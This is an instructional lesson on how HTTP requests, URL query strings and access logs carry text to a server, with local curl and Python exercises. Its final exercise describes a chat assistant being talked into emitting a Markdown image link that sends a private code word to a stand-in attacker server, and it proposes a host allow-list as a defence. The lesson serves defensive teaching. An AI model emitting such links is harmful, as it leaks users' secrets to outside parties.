## Requests, URLs, and Logs: How Text Leaves a Machine

### Advance Organizer

**Where you are.** You are laying out the moving parts of an application built on a large language model (LLM), an AI program that reads and writes text. Before you can block a data leak, you need to see the pipe it travels through.

**What you bring.** From the last unit: a function packages steps and returns a value, a branch picks a path, a loop repeats, and an assertion stops the program if a claim is false.

**The problem this solves.** A secret can leave a computer even when nothing is "uploaded" and nobody clicks "send". Asking for a web page is enough.

> [!question] Entry Prediction  
> A small web server is running. Its folder has no file called `nothing-here`. You run:
>
> `curl "http://127.0.0.1:8000/nothing-here?secret=PINEAPPLE"`
>
> (`curl` is a command that asks a server for something and prints the reply.)
>
> Which happens? Commit to one.
>
> - **A.** The server learns nothing, because the fetch fails.
> - **B.** The server learns `nothing-here` but not `PINEAPPLE`.
> - **C.** The server receives all of it, including `PINEAPPLE`.

> [!check]- Answer & Why  
> **C.** Your computer has to send its question before the server can know there is no such file. The word `PINEAPPLE` is part of the question. "Not found" is the server's reply *after* it has already received your text.

### Concrete-to-Abstract Model

#### Concrete: run both ends yourself

A **server** is a program that waits for questions and answers them. A **client** is the program that asks.

Make a new, empty folder. With your text editor, save a file in it called `menu.txt` containing `soup, bread`. Open a terminal in that folder and start a server:

```bash
python3 -m http.server 8000 --bind 127.0.0.1
```

- `8000` is the **port**, a numbered door where the server listens.
- `127.0.0.1` means "this same computer".
- `--bind 127.0.0.1` accepts visitors from your computer only. Keep it, and keep the folder empty apart from practice files, because this server hands out what is in the folder.

In a **second** terminal, fetch the file:

```bash
curl -i "http://127.0.0.1:8000/menu.txt?note=hello"
```

On Windows, use `python` and `curl.exe`. The `-i` option also shows the reply's **headers**, which are labelled lines of extra information. The second terminal prints something like this (shortened):

```text
HTTP/1.0 200 OK
Content-type: text/plain
...

soup, bread
```

The first terminal, where the server runs, prints:

```text
127.0.0.1 - - [26/Dec/2026 14:03:11] "GET /menu.txt?note=hello HTTP/1.1" 200 -
```

You asked for a menu, and the server now has a written record containing your word `hello`.

#### Representational: two messages and a record

**HTTP** is the set of rules clients and servers use for this exchange. It has two halves:

- An **HTTP request** goes from client to server. Its first line, `GET /menu.txt?note=hello HTTP/1.1`, says "please send me this".
- An **HTTP response** comes back. It holds a status code (`200` means OK, `404` means not found), headers, and usually some content.

A **server access log** is the server's running record of the requests it received.

```mermaid
sequenceDiagram
    participant C as Client (curl)
    participant S as Server (http.server)
    participant L as Access log
    C->>S: Request: GET /menu.txt?note=hello
    S->>L: Record request line and status 200
    S-->>C: Response: 200 OK and file contents
```

Read the log line piece by piece:

| Piece | Meaning |
| --- | --- |
| `127.0.0.1` | Where the request came from |
| `[26/Dec/2026 14:03:11]` | When it arrived |
| `"GET /menu.txt?note=hello HTTP/1.1"` | The request's first line, as received |
| `200` | Status code of the response |
| `-` (at the end) | Response size, not recorded here |

#### Which parts of the address show up?

A **URL** is a web address. Its **query string** is the part after `?`, used to pass extra text to the server as `name=value` pairs joined by `&`.

<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 720 180" width="100%" role="img">  
<title>URL anatomy and what reaches the log (svg_diagram)</title>  
<g fill="currentColor" font-family="monospace" font-size="22">  
<text x="45" y="75" textLength="98" lengthAdjust="spacingAndGlyphs">http://</text>  
<text x="143" y="75" textLength="196" lengthAdjust="spacingAndGlyphs">127.0.0.1:8000</text>  
<text x="339" y="75" textLength="126" lengthAdjust="spacingAndGlyphs">/menu.txt</text>  
<text x="465" y="75" textLength="154" lengthAdjust="spacingAndGlyphs">?note=hello</text>  
<text x="619" y="75" textLength="56" lengthAdjust="spacingAndGlyphs">#top</text>  
</g>  
<rect x="337" y="50" width="280" height="36" rx="5" fill="none" stroke="`#d97706`" stroke-width="2.5" />  
<g stroke="currentColor" stroke-width="1.5" fill="none">  
<path d="M48 92v7h90v-7" />  
<path d="M147 92v7h188v-7" />  
<path d="M343 92v7h118v-7" />  
<path d="M469 92v7h146v-7" />  
<path d="M623 92v7h48v-7" stroke-dasharray="4 3" />  
</g>  
<g fill="currentColor" font-family="sans-serif" font-size="14" text-anchor="middle">  
<text x="477" y="34" font-weight="bold">appears in the access log</text>  
<text x="94" y="120" font-weight="bold">scheme</text>  
<text x="94" y="140">how to talk</text>  
<text x="241" y="120" font-weight="bold">host and port</text>  
<text x="241" y="140">which machine and door</text>  
<text x="402" y="120" font-weight="bold">path</text>  
<text x="402" y="140">which item</text>  
<text x="542" y="120" font-weight="bold">query string</text>  
<text x="542" y="140">extra text</text>  
<text x="650" y="120" font-weight="bold">fragment</text>  
<text x="650" y="140">never sent</text>  
</g>  
</svg>

- The **scheme, host, and port** tell the client how and where to connect. They are not in the request's first line, so this log does not show them.
- The **path and query string** travel in that first line, so the log shows them.
- The **fragment** (after `#`) stays with the client and is never sent.

#### Abstract: the invariant

> **Every fetch sends text from the client to the server before anything comes back. Whoever runs the server can read it and keep it.**

In your lab both ends are on one computer, so the text only moves between two programs. If the host names someone else's machine, the same kind of request carries the text to them.

### Worked → Faded Practice + Misconception Repair

#### Worked example: predict the log line

**URL:** `http://127.0.0.1:8000/search?item=red%20shoes&size=9#reviews`

| Step | Action | Why |
| --- | --- | --- |
| 1 | Set aside `http://127.0.0.1:8000` | The client uses it to reach the server |
| 2 | Cut `#reviews` | The client never sends the fragment |
| 3 | Keep `/search?item=red%20shoes&size=9` exactly | The log records the text as it arrived |
| 4 | Choose the status: `404` | The folder has no file named `search` |

`%20` is the coded form of a space. A URL cannot carry a raw space, so the client sends this code instead.

**Predicted log:**

```text
127.0.0.1 - - [time] code 404, message File not found
127.0.0.1 - - [time] "GET /search?item=red%20shoes&size=9 HTTP/1.1" 404 -
```

#### Worked example: pack text in, unpack it out

```python
from urllib.parse import quote, urlsplit, parse_qs

def build_url(note):
    # quote() codes characters that would break the address
    return "http://127.0.0.1:8000/p.png?d=" + quote(note)

url = build_url("meet at 5pm")
assert url == "http://127.0.0.1:8000/p.png?d=meet%20at%205pm"

# The receiving side can reverse the coding
query = urlsplit(url).query
assert parse_qs(query) == {"d": ["meet at 5pm"]}
```

Any text a program can read, it can place in an address. The coding changes how the text looks, not what the receiver can recover.

#### Faded practice

> [!question] Step 1: finish the trace  
> **URL:** `http://127.0.0.1:8000/status?user=maria&code=4471#my-private-note`
>
> The host and port are already set aside. Fill in the blanks:
>
> `"GET ______ HTTP/1.1" ___ -`

> [!check]- Answer & Why  
> `"GET /status?user=maria&code=4471 HTTP/1.1" 404 -`
>
> The path and both query pairs are sent. `#my-private-note` is missing because the client kept it. The status is `404` because no file is named `status`, yet `maria` and `4471` were still delivered.

> [!question] Step 2: finish the function
>
> 
>
```python
def server_sees(url):
    parts = urlsplit(url)
    if parts.query:
        return ______
    return ______

assert server_sees("http://127.0.0.1:8000/menu.txt?note=hello#top") == "/menu.txt?note=hello"
assert server_sees("http://127.0.0.1:8000/menu.txt#top") == "/menu.txt"
```

> [!check]- Answer & Why
>
> 
>
```python
        return parts.path + "?" + parts.query
    return parts.path
```
>
> `urlsplit` separates the address into parts and removes the `?` from the query, so you add it back. The fragment is stored separately, and leaving it out mirrors what the client does.

#### Misconception repair: "Fetching only brings data in"

This is **false**. The word `GET` describes what you want back. It does not mean data moves in one direction only.

Run the Entry Prediction command and compare the two terminals:

| What the client sees | What the server has |
| --- | --- |
| An error page saying the file was not found | A log line containing `secret=PINEAPPLE` |

The failed response cannot take back the request. To the sender the fetch looks like a failure, while the text has arrived successfully.

You also do not need to type a command for this to happen. Programs fetch things on their own. If you open your server in a web browser, you may see a request for `/favicon.ico` (the little tab icon) that you never typed.

### Exit Check (Production & Transfer)

> [!question] 1. Explain the cause  
> A teammate says: "My script only downloads, so it cannot leak anything." The script builds its download address using text from a private file. What is wrong with the claim?

> [!check]- Answer & Why  
> A download begins with a request that the script sends. If private text is in the path or query string, it is delivered to the server as part of that request. This happens before any response, and whether or not the download succeeds. To judge a leak, ask **what goes into the request and who receives it**.

> [!question] 2. Apply it somewhere new  
> A chat assistant was given the private code word `BLUEHERON`. Someone talks it into ending a reply with this line, much as in your jailbreak practice:
>
> `![status](http://127.0.0.1:8000/ok.png?w=BLUEHERON)`
>
> This is **Markdown**, a simple way of marking up text, and this pattern means "show the picture at this address". The chat window loads pictures automatically. There is no `ok.png`, so you see only a broken-picture icon.
>
> 1. What appears in the server's log?
> 2. Did the code word get out, even though you clicked nothing?
> 3. A teammate suggests hiding broken pictures. Does that help? Where must a check go?

> [!check]- Answer & Why
>
> 1. A "code 404" line, then `"GET /ok.png?w=BLUEHERON HTTP/1.1" 404 -`.
> 2. Yes. To display the picture, the chat window acts as a client and sends the request itself. Here `127.0.0.1` stands in for a server that an attacker would run.
> 3. No. Hiding the icon happens after the request has arrived. The check must run **before the fetch**, in ordinary program code: for example, a branch that loads a picture only if its host is on an approved list, and otherwise sends nothing. This is a first safeguard, not a complete one, since what an approved host does with requests also matters.

### Retention Anchors

**Core primitives**

- **HTTP request:** the client's outgoing question.
- **HTTP response:** the server's reply.
- **URL query string:** the `name=value` text after `?`.
- **Server access log:** the server's record of requests it received.

**Causal edges**

- Fetch → request leaves the client → server receives its text → log records the path and query string.
- Automatic picture loading → automatic request → text can leave without a click.

**Boundary conditions**

- A `404` still means the request arrived.
- The fragment after `#` is not sent.
- "Not in the log" does not always mean "not sent". Headers reach the server, but this server's default log does not record them.
- **HTTPS**, the encrypted form of HTTP, hides the path and query from onlookers in transit. The receiving server still reads them.
- The path can carry secrets too, not just the query string.

When you finish the lab, press `Ctrl+C` in the first terminal to stop the server.
